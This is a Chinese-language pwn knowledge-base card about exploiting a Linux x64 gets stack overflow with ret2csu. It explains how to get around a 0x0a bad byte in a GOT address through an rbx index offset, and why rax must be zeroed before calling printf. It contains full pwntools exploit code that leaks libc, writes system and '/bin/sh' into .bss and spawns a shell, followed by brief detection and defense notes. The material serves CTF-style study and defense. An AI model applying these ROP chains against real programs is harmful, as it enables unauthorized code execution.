---
id: binary-pwn-rop-ret2csu-x64-gets-0x0a-got-address-rbx-index-rax-zero-printf
title: Linux x64 gets 栈溢出 ret2csu 链的两个坑：目标 GOT 地址含 0x0a 被 gets 当换行截断 → 用 call [r12+rbx*8] 的 rbx 索引偏移绕开坏字节；call GOT 里的 printf 前还须 rax=0
type: scenario
domain: binary
path: binary/pwn/rop
technique: ret2csu-gets-0x0a-truncation-rbx-index-rax-zero-printf
tags:
- pwn
- rop
- x64
- linux
- ret2csu
- badchars
- newline
- libc-leak
- gets
- printf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1526
  verified_at: '2026-12-22T11:20:56+08:00'
  notes: 已对照原文文字与 EXP 核对：gets 读入 0x40 栈缓冲（偏移 72）；csu pop6 0x40075a / 中段 0x400740 / 收尾 0x400656；printf@got=0x600af0 含 0x0a 被 gets 截断（栈上成 0x400f0），改 rbx=0x1f、r12=printf_got-0xf8=0x6009f8、rbp=0x20 并打印 gets@got，按 gets→system 偏移 0x2bdc0 算 system；call printf 前 rax=0x56 走不通，加 0x4005f3（eax 清零; pop rbp; ret）；随后 csu 调 gets 写 .bss 0x600b30/0x600b38，再令 r12=0x600b30、rdi=0x600b38 call [r12] 执行 system 得 shell；均与原文一致。30+ 外链图未下载，卡未依赖图内独有细节。未验证点：PoC 未复跑。
url: /docs/binary/pwn/rop/binary-pwn-rop-ret2csu-x64-gets-0x0a-got-address-rbx-index-rax-zero-printf/
draft: false
kb_aliases:
- gets 0x0a 截断 ROP
- GOT 地址含换行 截断
- r12+rbx*8 索引偏移绕坏字节
- ret2csu 坏字节绕过
- printf 前 rax=0
- rax 清零 gadget printf
- csu 链 rax 前置
- 0x0a GOT 地址
---

## 一句话结论

Linux x64 上 `gets` 栈溢出 + NX + 无 PIE、要用 `__libc_csu_init` 的 `call [r12+rbx*8]` 调 GOT 函数泄露 libc 时，会撞上两个坑：① 目标 GOT 项地址里带 `0x0a`（如 printf@got=0x600af0）会被 `gets` 当换行符提前截断 payload——可令 `r12 = 目标 - rbx*8`（rbx 取 0x1f 使 r12 无坏字节）并让 `rbp = rbx+1` 通过循环判断，用索引偏移在运行时算出目标地址，同时改泄露不含坏字节的另一 GOT 项（gets@got）再按偏移算 system；② 通过该 gadget 直接 `call` GOT 里的 printf 前必须让 `rax=0`（正常经 PLT 调用时 rax 恰为 0），否则 printf 内部依赖 rax 的跳转走不通、进程退出——先跳一个清零 eax 的 gadget（如 `xor eax,eax; ...; ret`）再进 csu gadget。

## 原理

- **前提**：x64 程序 `gets` 读入到 0x40 栈缓冲、无 canary、无 PIE、NX 开；只能靠 ROP 调 libc 函数。程序 GOT 里有 printf/gets/setvbuf，运行后 GOT 项即 libc 真地址；用 csu 的 `call [r12+rbx*8]` 调 printf 可打印任意地址内容（r14→rsi=要打印的地址，r15→edi=格式化串，r13→edx）。
- **坑 1：gets 遇到 0x0a 截断**。`gets` 以换行符（0x0a）结束读取；目标 GOT 地址 0x600af0 的字节序列 `f0 0a 60 00` 里含 0x0a，payload 写到这个字节就提前结束，后面的 ROP 链全部没写进去（原文实测栈上 r12 只被覆盖成 0x400f0）。
- **绕法（索引偏移）**：`call [r12+rbx*8]` 的有效地址是运行时算的，不必把目标地址原样写进链：取 `rbx=0x1f`、`r12 = 0x600af0 - 0xf8 = 0x6009f8`（无 0x0a 字节），则 `r12+rbx*8 = 0x600af0` 仍是原目标；csu 中段 `call` 后 `add rbx,1; cmp rbx,rbp; jnz` 要求 `rbp=rbx+1=0x20` 才不循环。为更稳妥，原文改为打印同样不含坏字节的 gets@got，用 gets→system 的偏移（0x2bdc0）算出 system。
- **坑 2：printf 前 rax 必须为 0**。原文单步发现 call 进 printf 后有一处跳转依赖 rax=0（正常经 PLT 调用 printf 时 rax 恰好为 0）；从 csu 链进入时 rax=0x56，跳转走不通，进程直接退出。原文找到「把 eax 置 0 后 `pop rbp; ret`」的 gadget（0x4005f3），先跳它把 eax 清零、弹掉一个 0，再 ret 到 pop6 段（0x40075a）。
- **完整链**：清零 eax → pop6（rbx=0x1f, rbp=0x20, r12=printf_got-0xf8, r13=0, r14=gets_got, r15=格式化串地址）→ 中段 `call [r12+rbx*8]` 打印 gets 的 libc 地址 → 尾部 add rsp,8 + 6 pop 后返回 vuln 重入。
- **写 .bss 再 system**：再构造一次 csu 调 gets，令 r15→rdi=0x600b30（.bss），输入 `p64(system_addr)+"/bin/sh"`；随后 r12=0x600b30（存着 system 地址）、r15→rdi=0x600b38（"/bin/sh"）、rbx=0、rbp=1，`call [r12]` 即 `system("/bin/sh")`。

## 触发条件

- Linux x64 栈溢出且输入经 `gets`/`fgets` 等以 0x0a 结束的函数读入（坏字节 0x0a 生效）；
- 程序无 PIE（GOT/代码地址固定）、NX 开、无 canary，有 `__libc_csu_init` 的 pop6 + `call [r12+rbx*8]` 两段 gadget；
- 目标 GOT 项地址含 0x0a 字节，但存在另一不含坏字节的 GOT 项可用于泄露；
- 需要经该 gadget 直接 call printf（而非 PLT）时，链中 rax 需为 0。

## 利用步骤

1. 确认 `gets` 溢出偏移（0x40 缓冲 + 8 字节 saved rbp = 72）与 csu 两段 gadget 地址（原文 pop6=0x40075a、中段=0x400740、收尾 7 个 0 后回 vuln 0x400656）。
2. 检查要调用的 GOT 地址字节是否含 0x0a：含则取 `rbx` 使 `r12 = 目标 - rbx*8` 不含坏字节（如 rbx=0x1f），`rbp = rbx+1`。
3. 若目标 GOT 含坏字节而另一 GOT 项不含，改泄露后者（如 gets@got），按两函数在 libc 中的偏移差算 system。
4. 在链首加清零 eax 的 gadget（如 `xor eax,eax; pop rbp; ret`）再进 pop6 段，保证 call 进 printf 时 rax=0。
5. 泄露 libc 后，再发一轮 csu 链调 gets 把 `system 地址 + "/bin/sh"` 写进 .bss；最后一轮令 r12 指向该地址、rdi 指向字符串，`call [r12]` 执行 system("/bin/sh")。

## PoC

原文 EXP 精简（x64，pwnlib；地址为原文环境）：

```python
from pwn import *
target = process('./rop')
elf = ELF('./rop')
gets_got = elf.got['gets']; printf_got = elf.got['printf']

rop  = b'a' * 72
rop += p64(0x4005f3)                  # eax 清零; pop rbp; ret —— printf 前 rax 须为 0
rop += p64(0x0)
rop += p64(0x40075a)                  # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
rop += p64(0x1f)                      # rbx=0x1f：r12+rbx*8 运行时落到 printf@got，且 r12 无 0x0a
rop += p64(0x20)                      # rbp=rbx+1，退出循环
rop += p64(printf_got - 0xf8)         # r12 = 0x6009f8（避开 0x600af0 里的 0x0a）
rop += p64(0x0)                       # r13 -> edx
rop += p64(gets_got)                  # r14 -> rsi：打印 gets 的 libc 地址
rop += p64(0x400784)                  # r15 -> edi：格式化串
rop += p64(0x400740)                  # 中段 call [r12+rbx*8]
rop += p64(0x0) * 7                   # add rsp,8 + 6 个 pop
rop += p64(0x400656)                  # 返回 vuln 重入
target.sendline(rop)
target.recvuntil(':'); target.recvuntil(': ')
leak = u64(target.recvline()[:-1].ljust(8, b'\x00'))
sys_addr = leak - 0x2bdc0             # gets 与 system 在 libc 的偏移差（原文环境）
```

```python
# 第二轮：csu 调 gets 把 system 地址与 /bin/sh 写进 .bss
rop2  = b'a' * 72 + p64(0x40075a)
rop2 += p64(0x0) + p64(0x1) + p64(gets_got) + p64(0x0) + p64(0x0) + p64(0x600b30)
rop2 += p64(0x400740) + p64(0x0) * 7 + p64(0x40075a)
# 第三轮：r12=0x600b30（存着 system 地址）、rdi=0x600b38（"/bin/sh"）→ call [r12] 即 system("/bin/sh")
rop2 += p64(0x0) + p64(0x1) + p64(0x600b30) + p64(0x0) + p64(0x0) + p64(0x600b38)
rop2 += p64(0x400740) + p64(0x0) * 7 + p64(0x400656)
target.sendline(rop2)
target.sendline(p64(sys_addr) + b'/bin/sh')
target.interactive()
```

## 变体与关联

- 关联：[[binary-pwn-rop-x64-csu-hidden-pop-rdi-rsi-gadgets]]（csu pop6 + call [r12+rbx*8] 万能 gadget 与隐藏 pop rdi/rsi）；[[binary-pwn-rop-ret2csu-write-got-leak-ret2libc]]（经典 ret2csu write(1, write@got) 泄露）；[[binary-pwn-rop-ret2csu-bss-binsh-libc-offset-mismatch]]（csu 调 read 写 /bin/sh 到 bss 再 system）；[[binary-pwn-rop-ret2csu-call-target-init-array-frame-dummy-rdx-preserve]]（GOT 被清零时改用 .init_array 指针）；[[binary-pwn-rop-x64-badchars-xor-encode-bss-inplace-decode]]（坏字符用 XOR 编码绕过，对比本卡的索引偏移绕法）。
- 变体：0x0a 以外的坏字节同样可用 `r12+rbx*8` 索引偏移绕开（rbx 需为整数值且 rbp=rbx+1）；`call [r15+rbx*8]` 映射（r15 为基址寄存器）时同理。
- 边界：目标 GOT 地址均含坏字节、或不存在可用的 csu 段时该绕法不成立；程序若用 read 等不忌 0x0a 的输入函数则无需绕；rax=0 这一坑只在直接 call 变参函数（printf 等，al 表示 XMM 参数个数）时出现，经 PLT 或非变参函数调用时不要求。

## 检测与防御

- 检测面（exploit 侧）：payload 中出现 `pop rbx..pop r15` 六连 pop + `call [r12+rbx*8]`，且 r12 落在 GOT 表项之前（r12 与 rbx 非零的索引组合）、链首出现清零 eax 的 gadget。
- 防御：编译开启 PIE/ASLR 使 GOT 与代码地址不可预测；Full RELRO 使 GOT 只读（防二次写）；避免使用 gets 等无界函数，改用 read/fgets 并做长度校验；栈保护（canary）。
